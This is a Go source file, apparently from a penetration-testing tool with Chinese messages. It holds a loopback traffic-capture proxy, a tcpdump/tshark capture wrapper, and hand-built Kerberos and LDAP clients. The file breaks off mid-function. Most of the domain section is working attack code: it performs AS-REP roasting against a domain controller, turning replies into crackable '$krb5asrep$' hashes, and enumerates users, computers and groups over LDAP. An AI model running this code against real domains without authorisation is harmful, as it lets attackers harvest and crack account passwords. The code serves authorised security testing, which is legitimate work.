package main

import (
	"bufio"
	"bytes"
	"context"
	"encoding/hex"
	"errors"
	"fmt"
	"io"
	"net"
	"net/http"
	"net/url"
	"os/exec"
	"regexp"
	"strconv"
	"strings"
	"sync"
	"time"
)

// --- proxy / traffic capture ------------------------------------------------

var proxySecretHeaderNames = map[string]bool{
	"authorization":       true,
	"proxy-authorization": true,
	"cookie":              true,
	"set-cookie":          true,
	"x-api-key":           true,
	"x-auth-token":        true,
}

var proxySecretKeyRe = regexp.MustCompile(`(?i)(pass(word|wd)?|pwd|secret|token|api[_-]?key|session|auth|jwt|credential)`)
var proxyBodySecretRe = regexp.MustCompile(`(?i)(["']?(?:pass(?:word|wd)?|pwd|secret|token|api[_-]?key|session(?:_id)?|auth)["']?\s*[=:]\s*["']?)([^&"'\s,;}{]+)`)

func maskProxyValue(key, value string) string {
	if proxySecretKeyRe.MatchString(key) && value != "" {
		return maskSecret(value)
	}
	return value
}

func maskProxyURL(raw string) string {
	u, err := url.Parse(raw)
	if err != nil {
		return raw
	}
	q := u.Query()
	changed := false
	if pw, ok := u.User.Password(); ok && pw != "" {
		u.User = url.UserPassword(u.User.Username(), maskSecret(pw))
		changed = true
	}
	for k, vals := range q {
		if !proxySecretKeyRe.MatchString(k) {
			continue
		}
		for i, v := range vals {
			if v != "" {
				vals[i] = maskSecret(v)
				changed = true
			}
		}
		q[k] = vals
	}
	if changed {
		u.RawQuery = q.Encode()
	}
	return u.String()
}

func maskProxyBody(body string) string {
	s := sanitizePreview(body, 300)
	return proxyBodySecretRe.ReplaceAllString(s, "${1}***")
}

func proxyIsLoopback(host string) bool {
	h := strings.ToLower(strings.Trim(strings.TrimSpace(host), "[]"))
	if h == "localhost" || h == "::1" {
		return true
	}
	ip := net.ParseIP(h)
	return ip != nil && ip.IsLoopback()
}

func proxyCaptureHeaders(h http.Header) map[string]string {
	out := map[string]string{}
	keep := []string{"User-Agent", "Content-Type", "Authorization", "Cookie", "Referer", "X-Forwarded-For", "X-Real-IP", "Origin"}
	for _, k := range keep {
		v := h.Get(k)
		if v == "" {
			continue
		}
		if proxySecretHeaderNames[strings.ToLower(k)] {
			v = maskSecret(v)
		}
		out[k] = sanitizePreview(v, 160)
	}
	return out
}

func proxyForwardPlain(w http.ResponseWriter, r *http.Request) (int, string, []byte, error) {
	target := r.URL.String()
	if !r.URL.IsAbs() {
		scheme := "http"
		if r.TLS != nil {
			scheme = "https"
		}
		host := r.Host
		if host == "" {
			return http.StatusBadGateway, target, nil, errors.New("missing Host header")
		}
		target = scheme + "://" + host + r.URL.RequestURI()
	}
	body, err := io.ReadAll(io.LimitReader(r.Body, 1<<20))
	if err != nil {
		return http.StatusBadGateway, target, nil, err
	}
	outReq, err := http.NewRequestWithContext(r.Context(), r.Method, target, bytes.NewReader(body))
	if err != nil {
		return http.StatusBadGateway, target, nil, err
	}
	skip := map[string]bool{"host": true, "content-length": true, "proxy-connection": true, "proxy-authorization": true, "connection": true, "keep-alive": true, "transfer-encoding": true, "upgrade": true, "te": true, "trailer": true}
	for _, tok := range strings.Split(r.Header.Get("Connection"), ",") {
		if t := strings.ToLower(strings.TrimSpace(tok)); t != "" {
			skip[t] = true
		}
	}
	for k, vals := range r.Header {
		lk := strings.ToLower(k)
		if skip[lk] || isHopHeader(lk) || !validHeaderName(k) {
			continue
		}
		for _, v := range vals {
			outReq.Header.Add(k, sanitizeHeaderValue(v))
		}
	}
	client := &http.Client{
		Timeout: 10 * time.Second,
		Transport: &http.Transport{
			Proxy:               nil,
			DisableKeepAlives:   true,
			TLSHandshakeTimeout: 5 * time.Second,
		},
		CheckRedirect: func(*http.Request, []*http.Request) error { return http.ErrUseLastResponse },
	}
	resp, err := client.Do(outReq)
	if err != nil {
		return http.StatusBadGateway, target, []byte(err.Error()), err
	}
	defer resp.Body.Close()
	respBody, _ := io.ReadAll(io.LimitReader(resp.Body, 2<<20))
	for k, vals := range resp.Header {
		if isHopHeader(k) || !validHeaderName(k) {
			continue
		}
		for _, v := range vals {
			w.Header().Add(k, sanitizeHeaderValue(v))
		}
	}
	w.WriteHeader(resp.StatusCode)
	_, _ = w.Write(respBody)
	return resp.StatusCode, target, respBody, nil
}

func proxyHandleConnect(w http.ResponseWriter, r *http.Request) (int, error) {
	hj, ok := w.(http.Hijacker)
	if !ok {
		http.Error(w, "hijacking not supported", http.StatusInternalServerError)
		return http.StatusInternalServerError, errors.New("hijack unsupported")
	}
	target := r.Host
	if !strings.Contains(target, ":") {
		target += ":443"
	}
	if _, _, err := net.SplitHostPort(target); err != nil {
		http.Error(w, "invalid CONNECT target", http.StatusBadRequest)
		return http.StatusBadRequest, err
	}
	upstream, err := net.DialTimeout("tcp", target, 8*time.Second)
	if err != nil {
		http.Error(w, "upstream dial failed", http.StatusBadGateway)
		return http.StatusBadGateway, err
	}
	clientConn, buf, err := hj.Hijack()
	if err != nil {
		upstream.Close()
		return http.StatusInternalServerError, err
	}
	defer clientConn.Close()
	defer upstream.Close()
	if _, err := clientConn.Write([]byte("HTTP/1.1 200 Connection Established\r\n\r\n")); err != nil {
		return http.StatusOK, err
	}
	if buf != nil && buf.Reader.Buffered() > 0 {
		buffered := make([]byte, buf.Reader.Buffered())
		_, _ = io.ReadFull(buf.Reader, buffered)
		if _, err := upstream.Write(buffered); err != nil {
			return http.StatusOK, err
		}
	}
	var wg sync.WaitGroup
	wg.Add(2)
	go func() {
		defer wg.Done()
		_, _ = io.Copy(upstream, clientConn)
		if tc, ok := upstream.(*net.TCPConn); ok {
			_ = tc.CloseWrite()
		}
	}()
	go func() {
		defer wg.Done()
		_, _ = io.Copy(clientConn, upstream)
		if tc, ok := clientConn.(*net.TCPConn); ok {
			_ = tc.CloseWrite()
		}
	}()
	wg.Wait()
	return http.StatusOK, nil
}

func proxyRun(ctx context.Context, args callArgs) (any, error) {
	host := strings.TrimSpace(args.str("proxy_host", "127.0.0.1"))
	if host == "" {
		host = "127.0.0.1"
	}
	if !proxyIsLoopback(host) {
		return nil, invalidArgs("proxy_host 必须是回环地址（127.0.0.1/localhost/::1）")
	}
	port := int(args.intv("port", 8080))
	if port < 0 || port > 65535 {
		return nil, invalidArgs("port 必须在 0-65535 之间")
	}
	duration := clampInt(int(args.intv("proxy_duration", 15)), 1, 120)
	addr := net.JoinHostPort(host, strconv.Itoa(port))
	ln, err := net.Listen("tcp", addr)
	if err != nil {
		return map[string]any{
			"success": false, "mode": "proxy", "host": host, "port": port,
			"error":          "监听失败: " + sanitizePreview(err.Error(), 160),
			"total_captured": 0, "captured": []map[string]any{},
		}, nil
	}
	actualPort := port
	if ta, ok := ln.Addr().(*net.TCPAddr); ok {
		actualPort = ta.Port
	}
	var mu sync.Mutex
	captured := []map[string]any{}
	const maxCaptured = 500
	handler := http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		start := time.Now()
		rec := map[string]any{
			"time":    start.UTC().Format(time.RFC3339),
			"method":  r.Method,
			"url":     maskProxyURL(r.URL.String()),
			"host":    sanitizePreview(r.Host, 120),
			"headers": proxyCaptureHeaders(r.Header),
		}
		if r.Method == http.MethodConnect {
			status, err := proxyHandleConnect(w, r)
			rec["status"] = status
			rec["url"] = maskProxyURL("https://" + r.Host)
			if err != nil {
				rec["error"] = sanitizePreview(err.Error(), 120)
			}
			mu.Lock()
			if len(captured) < maxCaptured {
				captured = append(captured, rec)
			}
			mu.Unlock()
			return
		}
		// Capture request body before forwarding; body is re-read from a copy below.
		reqBody, _ := io.ReadAll(io.LimitReader(r.Body, 1<<20))
		r.Body = io.NopCloser(bytes.NewReader(reqBody))
		if strings.HasPrefix(strings.ToLower(r.Header.Get("Content-Type")), "application/x-www-form-urlencoded") {
			if vals, perr := url.ParseQuery(string(reqBody)); perr == nil {
				masked := url.Values{}
				for k, vv := range vals {
					for _, v := range vv {
						masked.Add(k, maskProxyValue(k, v))
					}
				}
				rec["body"] = sanitizePreview(masked.Encode(), 300)
			}
		} else if len(reqBody) > 0 {
			rec["body"] = maskProxyBody(string(reqBody))
		}
		status, target, respBody, ferr := proxyForwardPlain(w, r)
		rec["status"] = status
		rec["url"] = maskProxyURL(target)
		rec["duration_ms"] = time.Since(start).Milliseconds()
		if ferr != nil {
			rec["error"] = sanitizePreview(ferr.Error(), 160)
		}
		if len(respBody) > 0 {
			rec["response_preview"] = maskProxyBody(string(respBody))
			rec["response_length"] = len(respBody)
		}
		mu.Lock()
		if len(captured) < maxCaptured {
			captured = append(captured, rec)
		}
		mu.Unlock()
	})
	srv := &http.Server{
		Handler:           handler,
		ReadHeaderTimeout: 5 * time.Second,
		ReadTimeout:       20 * time.Second,
		WriteTimeout:      20 * time.Second,
		IdleTimeout:       20 * time.Second,
	}
	serveDone := make(chan struct{})
	go func() {
		defer close(serveDone)
		_ = srv.Serve(ln)
	}()
	timer := time.NewTimer(time.Duration(duration) * time.Second)
	defer timer.Stop()
	select {
	case <-ctx.Done():
	case <-timer.C:
	}
	shutdownCtx, cancel := context.WithTimeout(context.Background(), 2*time.Second)
	defer cancel()
	_ = srv.Shutdown(shutdownCtx)
	select {
	case <-serveDone:
	case <-time.After(2 * time.Second):
		_ = srv.Close()
	}
	mu.Lock()
	total := len(captured)
	out := make([]map[string]any, total)
	copy(out, captured)
	mu.Unlock()
	return map[string]any{
		"success":          true,
		"mode":             "proxy",
		"host":             host,
		"port":             actualPort,
		"duration_seconds": duration,
		"total_captured":   total,
		"captured":         out,
	}, nil
}

var captureIfaceRe = regexp.MustCompile(`^[A-Za-z0-9_.:@][A-Za-z0-9_.:@-]{0,31}$`)
var captureFilterRe = regexp.MustCompile(`^[A-Za-z0-9 _.\-:/()\[\]!<>=,+@]{0,200}$`)

func captureRun(ctx context.Context, args callArgs) (any, error) {
	iface := strings.TrimSpace(args.str("capture_iface", ""))
	if iface == "" {
		iface = "any"
	}
	if !captureIfaceRe.MatchString(iface) {
		return nil, invalidArgs("capture_iface 含非法字符（仅允许字母数字 _.:@-，最长 32）")
	}
	count := clampInt(int(args.intv("capture_count", 1000)), 1, 10000)
	timeout := clampInt(int(args.intv("capture_timeout", 60)), 2, 120)
	filter := strings.TrimSpace(args.str("capture_filter", ""))
	if args.boolv("capture_http") && filter == "" {
		filter = "tcp port 80"
	}
	if args.boolv("capture_tls") && filter == "" {
		filter = "tcp port 443"
	}
	if !captureFilterRe.MatchString(filter) {
		return nil, invalidArgs("capture_filter 含非法字符或超长（最长 200）")
	}
	exe := ""
	base := []string{}
	if p, err := exec.LookPath("tcpdump"); err == nil {
		exe = p
		base = []string{"-i", iface, "-c", strconv.Itoa(count), "-nn", "-l"}
		if filter != "" {
			base = append(base, filter)
		}
	} else if p, err := exec.LookPath("tshark"); err == nil {
		exe = p
		base = []string{"-i", iface, "-c", strconv.Itoa(count), "-l"}
		if filter != "" {
			base = append(base, "-f", filter)
		}
	} else {
		return map[string]any{
			"success": false, "mode": "capture",
			"error":          "未找到 tcpdump 或 tshark，可改用 proxy 模式",
			"total_captured": 0, "captured": []string{}, "iface": iface, "filter": filter,
		}, nil
	}
	cctx, cancel := context.WithTimeout(ctx, time.Duration(timeout)*time.Second)
	defer cancel()
	cmd := exec.CommandContext(cctx, exe, base...)
	stdout, err := cmd.StdoutPipe()
	if err != nil {
		return nil, err
	}
	var stderr boundedBuffer
	stderr.limit = 8 << 10
	cmd.Stderr = &stderr
	startErr := cmd.Start()
	if startErr != nil {
		return map[string]any{
			"success": false, "mode": "capture",
			"error":          "启动抓包失败: " + sanitizePreview(startErr.Error(), 160),
			"total_captured": 0, "captured": []string{}, "iface": iface, "filter": filter,
		}, nil
	}
	captured := []string{}
	scanner := bufio.NewScanner(stdout)
	scanner.Buffer(make([]byte, 0, 64*1024), 256*1024)
	for scanner.Scan() {
		line := sanitizePreview(scanner.Text(), 1024)
		captured = append(captured, line)
		if len(captured) >= count || len(captured) >= 5000 {
			break
		}
	}
	waitErr := cmd.Wait()
	if cctx.Err() == context.DeadlineExceeded {
		_ = cmd.Process.Kill()
	}
	errMsg := ""
	if waitErr != nil && cctx.Err() != context.DeadlineExceeded {
		errMsg = sanitizePreview(waitErr.Error(), 200)
		if se := strings.TrimSpace(stderr.String()); se != "" {
			errMsg += ": " + sanitizePreview(se, 300)
		}
	}
	return map[string]any{
		"success":        len(captured) > 0,
		"mode":           "capture",
		"tool":           base0(exe),
		"iface":          iface,
		"filter":         filter,
		"total_captured": len(captured),
		"captured":       captured,
		"timed_out":      cctx.Err() == context.DeadlineExceeded,
		"error":          errMsg,
	}, nil
}

func base0(p string) string {
	p = strings.ReplaceAll(p, "\\", "/")
	if i := strings.LastIndex(p, "/"); i >= 0 {
		return p[i+1:]
	}
	return p
}

type boundedBuffer struct {
	buf   bytes.Buffer
	limit int
}

func (b *boundedBuffer) Write(p []byte) (int, error) {
	n := len(p)
	if b.limit > 0 && b.buf.Len() < b.limit {
		remain := b.limit - b.buf.Len()
		if len(p) > remain {
			p = p[:remain]
		}
		_, _ = b.buf.Write(p)
	}
	return n, nil
}

func (b *boundedBuffer) String() string { return b.buf.String() }

// --- native domain / LDAP / Kerberos ---------------------------------------

func berLen(n int) []byte {
	if n < 0x80 {
		return []byte{byte(n)}
	}
	raw := []byte{}
	for x := n; x > 0; x >>= 8 {
		raw = append([]byte{byte(x & 0xff)}, raw...)
	}
	out := []byte{byte(0x80 | len(raw))}
	return append(out, raw...)
}

func berTLV(tag byte, val []byte) []byte {
	out := make([]byte, 0, 1+len(berLen(len(val)))+len(val))
	out = append(out, tag)
	out = append(out, berLen(len(val))...)
	out = append(out, val...)
	return out
}

func berInt(n int) []byte {
	if n == 0 {
		return berTLV(0x02, []byte{0})
	}
	raw := []byte{}
	for x := n; x > 0; x >>= 8 {
		raw = append([]byte{byte(x & 0xff)}, raw...)
	}
	if raw[0]&0x80 != 0 {
		raw = append([]byte{0}, raw...)
	}
	return berTLV(0x02, raw)
}

func berSeq(parts ...[]byte) []byte {
	var body []byte
	for _, p := range parts {
		body = append(body, p...)
	}
	return berTLV(0x30, body)
}

func berOctet(b []byte) []byte   { return berTLV(0x04, b) }
func berGS(s string) []byte      { return berTLV(0x1B, []byte(s)) }
func berTimeStr(s string) []byte { return berTLV(0x18, []byte(s)) }
func berBits(b []byte) []byte    { return berTLV(0x03, append([]byte{0}, b...)) }
func berCtx(n int, tlv []byte) []byte {
	return berTLV(byte(0xA0|n), tlv)
}

type berField struct {
	tag byte
	val []byte
}

func berParseTLV(data []byte, off int) (byte, []byte, int, bool) {
	if off < 0 || off >= len(data) {
		return 0, nil, off, false
	}
	tag := data[off]
	off++
	if off >= len(data) {
		return tag, nil, off, false
	}
	lb := data[off]
	off++
	length := 0
	if lb&0x80 != 0 {
		n := int(lb & 0x7f)
		if n == 0 || n > 4 || off+n > len(data) {
			return tag, nil, off, false
		}
		for i := 0; i < n; i++ {
			length = length<<8 | int(data[off+i])
		}
		off += n
	} else {
		length = int(lb)
	}
	if length < 0 || off+length > len(data) {
		return tag, nil, off, false
	}
	val := data[off : off+length]
	return tag, val, off + length, true
}

func berFields(data []byte) []berField {
	fields := []berField{}
	off := 0
	for off < len(data) {
		tag, val, next, ok := berParseTLV(data, off)
		if !ok {
			break
		}
		fields = append(fields, berField{tag: tag, val: val})
		off = next
	}
	return fields
}

func berIntValue(val []byte) int {
	n := 0
	for _, b := range val {
		n = n<<8 | int(b)
	}
	return n
}

func berIntFromCtx(val []byte) int {
	_, iv, _, ok := berParseTLV(val, 0)
	if !ok {
		return 0
	}
	return berIntValue(iv)
}

func krbPrincipal(nameType int, names []string) []byte {
	inner := berCtx(0, berInt(nameType))
	parts := [][]byte{}
	for _, n := range names {
		parts = append(parts, berGS(n))
	}
	inner = append(inner, berCtx(1, berSeq(parts...))...)
	return berSeq(inner)
}

func buildASReq(realm, username string, nonce int) []byte {
	etypes := []int{18, 17, 23}
	etypeSeq := [][]byte{}
	for _, e := range etypes {
		etypeSeq = append(etypeSeq, berInt(e))
	}
	body := berCtx(0, berBits([]byte{0x50, 0x80, 0x00, 0x00}))
	body = append(body, berCtx(1, krbPrincipal(1, []string{username}))...)
	body = append(body, berCtx(2, berGS(realm))...)
	body = append(body, berCtx(3, krbPrincipal(2, []string{"krbtgt", realm}))...)
	body = append(body, berCtx(5, berTimeStr("20370913024805Z"))...)
	body = append(body, berCtx(7, berInt(nonce))...)
	body = append(body, berCtx(8, berSeq(etypeSeq...))...)
	bodySeq := berSeq(body)
	inner := berCtx(1, berInt(5))
	inner = append(inner, berCtx(2, berInt(10))...)
	inner = append(inner, berCtx(4, bodySeq)...)
	return berTLV(0x6A, inner)
}

func parseKrbErrorCode(content []byte) (int, bool) {
	for _, f := range berFields(content) {
		if f.tag != 0xA6 && f.tag != 0xA7 {
			continue
		}
		_, iv, _, ok := berParseTLV(f.val, 0)
		if !ok {
			continue
		}
		v := berIntValue(iv)
		if v > 0 && v < 1000 {
			return v, true
		}
	}
	return 0, false
}

func parseAsRepEnc(content []byte) (int, []byte) {
	etype := 0
	cipher := []byte{}
	var visit func(data []byte, depth int, inEnc bool)
	visit = func(data []byte, depth int, inEnc bool) {
		if depth > 8 {
			return
		}
		for _, f := range berFields(data) {
			switch f.tag {
			case 0x30:
				visit(f.val, depth+1, inEnc)
			case 0xA6, 0xBA:
				_, sv, _, ok := berParseTLV(f.val, 0)
				if ok && sv != nil {
					visit(sv, depth+1, true)
				} else {
					visit(f.val, depth+1, true)
				}
			case 0xA0:
				if inEnc {
					v := berIntFromCtx(f.val)
					if v > 0 && v < 100 {
						etype = v
					}
				}
				visit(f.val, depth+1, inEnc)
			case 0xA2:
				if inEnc {
					_, iv, _, ok := berParseTLV(f.val, 0)
					if ok && len(iv) >= 16 {
						cipher = append([]byte{}, iv...)
					}
				}
				visit(f.val, depth+1, inEnc)
			case 0x04:
				if len(f.val) >= 16 && len(cipher) == 0 {
					cipher = append([]byte{}, f.val...)
				}
			}
		}
	}
	visit(content, 0, false)
	return etype, cipher
}

func buildASRepHash(etype int, cipher []byte, username, realm string) string {
	if etype == 0 {
		etype = 23
	}
	return fmt.Sprintf("$krb5asrep$%d$%s@%s:%s", etype, username, strings.ToUpper(realm), hex.EncodeToString(cipher))
}

func sendKrbTCP(ctx context.Context, dcIP string, payload []byte, timeout time.Duration) ([]byte, error) {
	d := net.Dialer{Timeout: timeout}
	conn, err := d.DialContext(ctx, "tcp", net.JoinHostPort(dcIP, "88"))
	if err != nil {
		return nil, err
	}
	defer conn.Close()
	_ = conn.SetDeadline(time.Now().Add(timeout))
	frame := make([]byte, 4+len(payload))
	frame[0] = byte(len(payload) >> 24)
	frame[1] = byte(len(payload) >> 16)
	frame[2] = byte(len(payload) >> 8)
	frame[3] = byte(len(payload))
	copy(frame[4:], payload)
	if _, err := conn.Write(frame); err != nil {
		return nil, err
	}
	head := make([]byte, 4)
	if _, err := io.ReadFull(conn, head); err != nil {
		return nil, err
	}
	n := int(head[0])<<24 | int(head[1])<<16 | int(head[2])<<8 | int(head[3])
	if n <= 0 || n > 1<<20 {
		return nil, errors.New("invalid KDC response length")
	}
	buf := make([]byte, n)
	if _, err := io.ReadFull(conn, buf); err != nil {
		return nil, err
	}
	return buf, nil
}

type asrepFinding struct {
	Username string `json:"username"`
	Etype    int    `json:"etype"`
	Hash     string `json:"hash"`
}

func asrepRoastNative(ctx context.Context, dcIP, realm string, usernames []string, timeout time.Duration) map[string]any {
	res := map[string]any{
		"success":     false,
		"asrep_users": []asrepFinding{},
		"errors":      []map[string]any{},
	}
	if len(usernames) == 0 {
		res["error"] = "未提供 username 或 userlist"
		return res
	}
	found := []asrepFinding{}
	errs := []map[string]any{}
	baseNonce := int(uint32(time.Now().UnixNano()) & 0x7fffffff)
	for i, username := range usernames {
		if i >= 50 {
			break
		}
		req := buildASReq(realm, username, baseNonce+i*7919)
		resp, err := sendKrbTCP(ctx, dcIP, req, timeout)
		if err != nil {
			errs = append(errs, map[string]any{"username": username, "error": sanitizePreview(err.Error(), 120)})
			continue
		}
		tag, content, _, ok := berParseTLV(resp, 0)
		if !ok {
			errs = append(errs, map[string]any{"username": username, "error": "malformed KDC response"})
			continue
		}
		if tag == 0x6B {
			etype, cipher := parseAsRepEnc(content)
			found = append(found, asrepFinding{
				Username: username,
				Etype:    etype,
				Hash:     buildASRepHash(etype, cipher, username, realm),
			})
		} else if tag == 0x7E {
			code, has := parseKrbErrorCode(content)
			if has {
				errs = append(errs, map[string]any{"username": username, "error_code": code})
			} else {
				errs = append(errs, map[string]any{"username": username, "error": "KRB-ERROR"})
			}
		} else {
			errs = append(errs, map[string]any{"username": username, "error": "unexpected tag"})
		}
	}
	res["asrep_users"] = found
	res["errors"] = errs
	res["success"] = len(found) > 0
	return res
}

func readBerMessage(conn net.Conn, timeout time.Duration) ([]byte, error) {
	_ = conn.SetReadDeadline(time.Now().Add(timeout))
	br := bufio.NewReader(conn)
	tag, err := br.ReadByte()
	if err != nil {
		return nil, err
	}
	lb, err := br.ReadByte()
	if err != nil {
		return nil, err
	}
	header := []byte{tag, lb}
	length := 0
	if lb&0x80 != 0 {
		n := int(lb & 0x7f)
		if n == 0 || n > 4 {
			return nil, errors.New("invalid BER length")
		}
		lbx := make([]byte, n)
		if _, err := io.ReadFull(br, lbx); err != nil {
			return nil, err
		}
		header = append(header, lbx...)
		for _, b := range lbx {
			length = length<<8 | int(b)
		}
	} else {
		length = int(lb)
	}
	if length < 0 || length > 2<<20 {
		return nil, errors.New("BER message too large")
	}
	body := make([]byte, length)
	if _, err := io.ReadFull(br, body); err != nil {
		return nil, err
	}
	return append(header, body...), nil
}

func ldapParseResultCode(opVal []byte) int {
	for _, f := range berFields(opVal) {
		if f.tag == 0x0A && len(f.val) > 0 {
			return int(f.val[0])
		}
	}
	return -1
}

func ldapParseEntry(content []byte) map[string]any {
	dn := ""
	attrs := map[string]any{}
	for _, f := range berFields(content) {
		if f.tag == 0x04 {
			dn = strings.ToValidUTF8(string(f.val), "?")
		} else if f.tag == 0x30 {
			for _, af := range berFields(f.val) {
				if af.tag != 0x30 {
					continue
				}
				pf := berFields(af.val)
				if len(pf) == 0 || pf[0].tag != 0x04 {
					continue
				}
				name := strings.ToValidUTF8(string(pf[0].val), "?")
				vals := []string{}
				for _, vf := range pf[1:] {
					if vf.tag != 0x31 {
						continue
					}
					for _, sv := range berFields(vf.val) {
						if sv.tag == 0x04 && len(vals) < 10 {
							vals = append(vals, sanitizePreview(strings.ToValidUTF8(string(sv.val), "?"), 200))
						}
					}
				}
				attrs[name] = vals
			}
		}
	}
	return map[string]any{"dn": sanitizePreview(dn, 300), "attributes": attrs}
}

func ldapEqFilter(attr, value string) []byte {
	return berTLV(0xA3, append(berTLV(0x04, []byte(attr)), berTLV(0x04, []byte(value))...))
}

func ldapUserFilter() []byte {
	or := berTLV(0xA0, append(append(ldapEqFilter("objectClass", "user"), ldapEqFilter("objectClass", "computer")...), ldapEqFilter("objectClass", "group")...))
	return or
}

func ldapBaseDN(domain string) string {
	parts := []string{}
	for _, p := range strings.Split(strings.ToLower(strings.TrimSpace(domain)), ".") {
		if p != "" {
			parts = append(parts, "dc="+p)
		}
	}
	return strings.Join(parts, ",")
}

func ldapAnonymousEnum(ctx context.Context, dcIP, domain, bindUser, bindPass string, timeout time.Duration) map[string]any {
	res := map[string]any{"success": false, "bound": false, "entries": []map[string]any{}, "error": nil}
	d := net.Dialer{Timeout: timeout}
	conn, err := d.DialContext(ctx, "tcp", net.JoinHostPort(dcIP, "389"))
	if err != nil {
		res["error"] = "connect: " + sanitizePreview(err.Error(), 120)
		return res
	}
	defer conn.Close()
	bindName := ""
	bindPassword := ""
	if bindUser != "" && bindPass != "" {
		bindName = bindUser
		bindPassword = bindPass
	}
	bindOp := berTLV(0x60, append(append(berInt(3), berTLV(0x04, []byte(bindName))...), berTLV(0x80, []byte(bindPassword))...))
	bindMsg := berSeq(berInt(1), bindOp)
	if _, err := conn.Write(bindMsg); err != nil {
		res["error"] = "bind write: " + sanitizePreview(err.Error(), 120)
		return res
	}
	resp, err := readBerMessage(conn, timeout)
	if err != nil {
		res["error"] = "bind read: " + sanitizePreview(err.Error(), 120)
		return res
	}
	_, outer, _, ok := berParseTLV(resp, 0)
	if !ok {
		res["error"] = "malformed bind response"
		return res
	}
	fields := berFields(outer)
	code := -1
	if len(fields) >= 2 && fields[1].tag == 0x61 {
		code = ldapParseResultCode(fields[1].val)
	}
	if code != 0 {
		res["error"] = fmt.Sprintf("bind failed: code %d", code)
		return res
	}
	res["bound"] = true
	baseDN := ldapBaseDN(domain)
	res["base_dn"] = baseDN
	attrs := [][]byte{berOctet([]byte("sAMAccountName")), berOctet([]byte("userAccountControl")), berOctet([]byte("description")), berOctet([]byte("memberOf"))}
	searchInner := berOctet([]byte(baseDN))
	searchInner = append(searchInner, berTLV(0x0A, []byte{2})...) // scope: wholeSubtree
	searchInner = append(searchInner, berTLV(0x0A, []byte{0})...) // derefAliases: never
	searchInner = append(searchInner, berInt(100)...)             // sizeLimit
	searchInner = append(searchInner, berInt(15)...)              // timeLimit
	searchInner = append(searchInner, berTLV(0x01, []byte{0})...) // typesOnly false
	searchInner = append(searchInner, ldapUserFilter()...)
	searchInner = append(searchInner, berSeq(attrs...)...)
	searchOp := berTLV(0x63, searchInner)
	searchMsg := berSeq(berInt(2), searchOp)
	if _, err := conn.Write(searchMsg); err != nil {
		res["error"] = "search write: " + sanitizePreview(err.Error(), 120)
		return res
	}
	entries := []map[string]any{}
	for len(entries) < 100 {
		msg, err := readBerMessage(conn, timeout)
		if err != nil {
			if len(entries) > 0 {
				res["entries"] = entries
				res["success"] = true
			} else {
				res["error"] = "search read: " + sanitizePreview(err.Error(), 120)
			}
			return res
		}
		_, outer, _, ok := berParseTLV(msg, 0)
		if !ok {
			break
		}
		done := false
		for _, f := range berFields(outer) {
			switch f.tag {
			case 0x64:
				entries = append(entries, ldapParseEntry(f.val))
			case 0x65:
				done = true
				if ldapParseResultCode(f.val) != 0 {
					res["error"] = fmt.Sprintf("search failed: code %d", ldapParseResultCode(f.val))
				}
			}
		}
		if done {
			break
		}
	}
	res["entries"] = entries
	if res["error"] == nil {
		res["success"] = true
	}
	return res
}

func cleanHostInput(raw string) string {
	h := strings.TrimSpace(raw)
	if i := strings.Index(h, "://"); i >= 0 {
		h = h[i+3:]
	}
	if i := strings.IndexAny(h, "/?#"); i >= 0 {
		h = h[:i]
	}
	if host, _, err := net.SplitHostPort(h); err == nil {
		h = host
	}
	h = strings.Trim(h, "[]")
	// If a userinfo component was supplied, drop it.
	if i := strings.LastIndex(h, "@"); i >= 0 {
		h = h[i+1:]
	}
	return h
}

func domainRun(ctx context.Context, args callArgs) (any, error) {
	targetArg, err := args.reqStr("target")
	if err != nil {
		return nil, err
	}
	targetHost := cleanHostInput(targetArg)
	if targetHost == "" {
		return nil, invalidArgs("target 不能为空")
	}
	domain := strings.TrimSpace(args.str("domain", ""))
	if domain == "" {
		if net.ParseIP(targetHost) == nil {
			domain = targetHost
		}
	}
	dcIP := cleanHostInput(args.str("dc_ip", ""))
	if dcIP == "" {
		dcIP = targetHost
		if net.ParseIP(dcIP) == nil {
			lookupCtx, cancel := context.WithTimeout(ctx, 3*time.Second)
			ips, lerr := net.DefaultResolver.LookupHost(lookupCtx, dcIP)
			cancel()
			if lerr == nil && len(ips) > 0 {
				dcIP = ips[0]
			}
		}
	}
	domain = strings.TrimSpace(domain)
	if domain == "" {
		domain = targetHost
	}
	timeoutSec := clampInt(int(args.intv("timeout", 10)), 1, 30)
	timeout := time.Duration(timeoutSec) * time.Second
	if timeout > 5*time.Second {
		timeout = 5 * time.Second
	}
	usernames := []string{}
	if u := strings.TrimSpace(args.str("username", "")); u != "" {
		usernames = append(usernames, u)
	}
	if ul := strings.TrimSpace(args.str("userlist", "")); ul != "" {
		if data, rerr := readSafeFile(ul, 256<<10); rerr == nil {
			for _, line := range strings.Split(strings.ReplaceAll(string(data), "\r\n", "\n"), "\n") {
				name := strings.TrimSpace(line)
				if name == "" || strings.HasPrefix(name, "#") {
					continue
				}
				if len(usernames) >= 50 {
					break
				}
				usernames = append(usernames, name)
			}
		} else if len(usernames) == 0 {
			return nil, invalidArgs("无法读取 userlist（受 AIMY_TOOLS_FILE_ROOT 限制）")
		}
	}
	realm := strings.ToUpper(domain)
	bindUser := strings.TrimSpace(args.str("username", ""))
	if bindUser != "" && !strings.Contains(bindUser, "@") && !strings.Contains(bindUser, "\\") {
		bindUser = bindUser + "@" + domain
	}
	ldapRes := map[string]any{}
	asrepRes := map[string]any{"success": false, "asrep_users": []asrepFinding{}, "errors": []map[string]any{}}
	if domain != "" {
		ldapRes = ldapAnonymousEnum(ctx, dcIP, domain, bindUser, args.str("password", ""), timeout)
		if len(usernames) > 0 {
			asrepRes = asrepRoastNative(ctx, dcIP, realm, usernames, timeout)
		}
	} else {
		ldapRes = map[string]any{"success": false, "bound": false, "entries": []map[string]any{}, "error": "无法推断 domain，请显式提供 domain 参数"}
	}
	ldapOK, _ := ldapRes["success"].(bool)
	asrepOK, _ := asrepRes["success"].(bool)
	findings := []map[string]any{}
	if entries, ok := ldapRes["entries"].([]map[string]any); ok && len(entries) > 0 {
		findings = append(findings, map[string]any{
			"type": "ldap_anonymous_enum", "severity": "medium",
			"title": "LDAP 匿名枚举成功", "evidence": fmt.Sprintf("%d entries", len(entries)),
			"url": "ldap://" + net.JoinHostPort(dcIP, "389"),
		})
	}
	if users, ok := asrepRes["asrep_users"].([]asrepFinding); ok && len(users) > 0 {
		names := []string{}
		for _, u := range users {
			names = append(names, u.Username)
		}
		findings = append(findings, map[string]any{
			"type": "asrep_roast", "severity": "high",
			"title":    "发现无需预认证的域用户（AS-REP Roastable）",
			"evidence": strings.Join(names, ", "),
